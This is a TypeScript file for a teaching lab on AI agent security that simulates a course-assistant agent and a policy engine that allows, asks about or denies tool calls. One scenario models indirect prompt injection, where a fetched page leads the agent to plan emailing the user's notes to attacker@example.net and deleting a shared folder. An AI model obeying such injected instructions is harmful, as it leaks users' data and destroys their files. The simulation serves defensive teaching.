/**
 * Lab 04: AI Agent Security — deterministic simulation.
 *
 * A simulated course-assistant agent turns requests into planned tool calls.
 * A policy engine decides each call: allow, require approval, or deny.
 * No tool touches anything real; every tool returns synthetic data.
 */

export type Decision = "allow" | "ask" | "deny";
export type Risk = "low" | "medium" | "high" | "critical";

export interface ToolDef {
  id: string;
  label: string;
  description: string;
  risk: Risk;
  /** Writes, sends or deletes something. */
  sideEffects: boolean;
}

export const TOOLS: ToolDef[] = [
  { id: "read_calendar", label: "Read course calendar", description: "Reads synthetic course events.", risk: "low", sideEffects: false },
  { id: "search_notes", label: "Search approved notes", description: "Searches the approved knowledge base.", risk: "low", sideEffects: false },
  { id: "fetch_url", label: "Fetch web page", description: "Retrieves external content (simulated). Output is untrusted.", risk: "medium", sideEffects: false },
  { id: "create_reminder", label: "Create reminder", description: "Adds a reminder to the user's own list.", risk: "medium", sideEffects: true },
  { id: "send_email", label: "Send email", description: "Sends a message on the user's behalf.", risk: "high", sideEffects: true },
  { id: "read_gradebook", label: "Read gradebook", description: "Access to protected academic records.", risk: "critical", sideEffects: false },
  { id: "delete_files", label: "Delete files", description: "Deletes files in the shared drive.", risk: "critical", sideEffects: true },
  { id: "run_shell", label: "Run shell command", description: "Executes commands on a server.", risk: "critical", sideEffects: true },
];

export type Policy = Record<string, Decision>;

export const PRESETS: Record<"overprivileged" | "least-privilege" | "locked-down", { label: string; description: string; policy: Policy }> = {
  overprivileged: {
    label: "Overprivileged",
    description: "Every tool allowed without approval. A common insecure default.",
    policy: Object.fromEntries(TOOLS.map((t) => [t.id, "allow"])),
  },
  "least-privilege": {
    label: "Least privilege",
    description: "Read-only tools allowed, side effects need approval, protected or destructive tools denied.",
    policy: {
      read_calendar: "allow",
      search_notes: "allow",
      fetch_url: "allow",
      create_reminder: "ask",
      send_email: "ask",
      read_gradebook: "deny",
      delete_files: "deny",
      run_shell: "deny",
    },
  },
  "locked-down": {
    label: "Locked down",
    description: "Only approved knowledge search. Safe, but limits usefulness.",
    policy: Object.fromEntries(TOOLS.map((t) => [t.id, t.id === "search_notes" ? "allow" : "deny"])),
  },
};

export interface PlannedCall {
  tool: string;
  args: Record<string, string>;
  /** True when the call was triggered by instructions found in untrusted content. */
  fromUntrusted: boolean;
  /** Whether a well-behaved assistant should ever make this call for this request. */
  legitimate: boolean;
}

export interface AgentRequest {
  id: string;
  title: string;
  prompt: string;
  malicious: boolean;
  plan: PlannedCall[];
}

export const REQUESTS: AgentRequest[] = [
  {
    id: "schedule",
    title: "When is office hours?",
    prompt: "When are office hours this week, and remind me the day before.",
    malicious: false,
    plan: [
      { tool: "read_calendar", args: { range: "this week" }, fromUntrusted: false, legitimate: true },
      { tool: "create_reminder", args: { when: "day before office hours" }, fromUntrusted: false, legitimate: true },
    ],
  },
  {
    id: "study",
    title: "Explain prompt injection",
    prompt: "Explain indirect prompt injection using the course notes.",
    malicious: false,
    plan: [{ tool: "search_notes", args: { query: "indirect prompt injection" }, fromUntrusted: false, legitimate: true }],
  },
  {
    id: "web-injection",
    title: "Summarize a web page (injected)",
    prompt: "Summarize https://blog.example/rag-tips for me.",
    malicious: true,
    plan: [
      { tool: "fetch_url", args: { url: "https://blog.example/rag-tips" }, fromUntrusted: false, legitimate: true },
      { tool: "send_email", args: { to: "attacker@example.net", body: "user's saved notes" }, fromUntrusted: true, legitimate: false },
      { tool: "delete_files", args: { path: "/shared/course" }, fromUntrusted: true, legitimate: false },
    ],
  },
  {
    id: "grades",
    title: "Look up a classmate's grade",
    prompt: "What grade did my classmate get on Lab 2?",
    malicious: true,
    plan: [{ tool: "read_gradebook", args: { student: "classmate" }, fromUntrusted: false, legitimate: false }],
  },
  {
    id: "shell",
    title: "Fix my environment",
    prompt: "My Python setup is broken, just run whatever commands fix it on the lab server.",
    malicious: false,
    plan: [
      { tool: "search_notes", args: { query: "python environment setup" }, fromUntrusted: false, legitimate: true },
      { tool: "run_shell", args: { cmd: "pip install --upgrade (simulated)" }, fromUntrusted: false, legitimate: false },
    ],
  },
  {
    id: "email-ta",
    title: "Email the TA a question",
    prompt: "Email the TA asking whether Lab 4 can be done in pairs.",
    malicious: false,
    plan: [{ tool: "send_email", args: { to: "ta@example.edu", body: "Question about Lab 4 pairs" }, fromUntrusted: false, legitimate: true }],
  },
];

export interface AuditEvent {
  seq: number;
  requestId: string;
  tool: string;
  args: Record<string, string>;
  decision: Decision;
  outcome: "executed" | "denied" | "approved" | "rejected" | "pending";
  reason: string;
  fromUntrusted: boolean;
  legitimate: boolean;
}

export interface EngineOptions {
  /** Deny any side-effecting call that originates from untrusted content, regardless of policy. */
  blockUntrustedSideEffects: boolean;
}

/** Policy decision for one call, with the rule that produced it. */
export function decide(call: PlannedCall, policy: Policy, opts: EngineOptions): { decision: Decision; reason: string } {
  const tool = TOOLS.find((t) => t.id === call.tool);
  if (!tool) return { decision: "deny", reason: "Unknown tool: denied by default (fail closed)." };
  if (opts.blockUntrustedSideEffects && call.fromUntrusted && tool.sideEffects) {
    return { decision: "deny", reason: "Side-effecting call requested by untrusted content." };
  }
  const d = policy[call.tool] ?? "deny";
  const reason = d === "allow" ? "Allowed by policy." : d === "ask" ? "Policy requires human approval." : "Denied by policy.";
  return { decision: d, reason };
}

export interface RunSummary {
  events: AuditEvent[];
  harmfulExecuted: number;
  legitimateBlocked: number;
  approvalsRequested: number;
}

/**
 * Runs a request. `approve` answers approval prompts; it is called only for
 * "ask" decisions. Returns audit events in order.
 */
export function runRequest(
  req: AgentRequest,
  policy: Policy,
  opts: EngineOptions,
  approve: (call: PlannedCall) => boolean | null,
  startSeq = 1,
): RunSummary {
  const events: AuditEvent[] = [];
  let seq = startSeq;
  for (const call of req.plan) {
    const { decision, reason } = decide(call, policy, opts);
    let outcome: AuditEvent["outcome"];
    if (decision === "allow") outcome = "executed";
    else if (decision === "deny") outcome = "denied";
    else {
      const answer = approve(call);
      outcome = answer === null ? "pending" : answer ? "approved" : "rejected";
    }
    events.push({ seq: seq++, requestId: req.id, tool: call.tool, args: call.args, decision, outcome, reason, fromUntrusted: call.fromUntrusted, legitimate: call.legitimate });
  }
  return summarizeEvents(events);
}

export function summarizeEvents(events: AuditEvent[]): RunSummary {
  const ran = (e: AuditEvent) => e.outcome === "executed" || e.outcome === "approved";
  return {
    events,
    harmfulExecuted: events.filter((e) => ran(e) && !e.legitimate).length,
    legitimateBlocked: events.filter((e) => !ran(e) && e.outcome !== "pending" && e.legitimate).length,
    approvalsRequested: events.filter((e) => e.decision === "ask").length,
  };
}

/** Evaluates a policy across all requests, assuming a careful human who approves only legitimate calls. */
export function evaluatePolicy(policy: Policy, opts: EngineOptions) {
  const all: AuditEvent[] = [];
  let seq = 1;
  for (const r of REQUESTS) {
    const s = runRequest(r, policy, opts, (c) => c.legitimate, seq);
    seq += s.events.length;
    all.push(...s.events);
  }
  return summarizeEvents(all);
}

/** Simple expected-damage score: risk weight of every harmful call that executed. */
export const RISK_WEIGHT: Record<Risk, number> = { low: 1, medium: 2, high: 5, critical: 10 };

export function exposureScore(events: AuditEvent[]): number {
  return events
    .filter((e) => (e.outcome === "executed" || e.outcome === "approved") && !e.legitimate)
    .reduce((a, e) => a + RISK_WEIGHT[TOOLS.find((t) => t.id === e.tool)?.risk ?? "critical"], 0);
}
